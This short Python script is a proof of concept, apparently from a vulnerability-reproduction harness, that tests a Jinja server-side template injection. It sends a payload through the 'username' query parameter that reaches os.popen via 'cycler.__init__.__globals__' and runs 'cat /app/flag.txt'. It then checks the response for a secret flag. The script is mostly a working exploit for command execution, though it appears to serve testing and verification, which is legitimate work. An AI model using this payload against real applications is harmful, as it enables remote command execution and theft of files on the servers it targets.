"""SSTI variant: a different root gadget (``cycler``), same os.popen sink.

Reaches ``os`` through ``cycler.__init__.__globals__`` instead of ``lipsum``,
showing the injection does not depend on one particular Jinja global. Same
contract as ``poc_target.py``; never prints the flag.
"""
import os
import sys
import urllib.parse
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")
payload = '{{ cycler.__init__.__globals__.os.popen("cat /app/flag.txt").read() }}'
url = f"{base}/?" + urllib.parse.urlencode({"username": payload})

try:
    body = urllib.request.urlopen(url, timeout=20).read().decode("utf-8", "replace")
except Exception:
    print("inconclusive")
    sys.exit(2)

if flag in body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
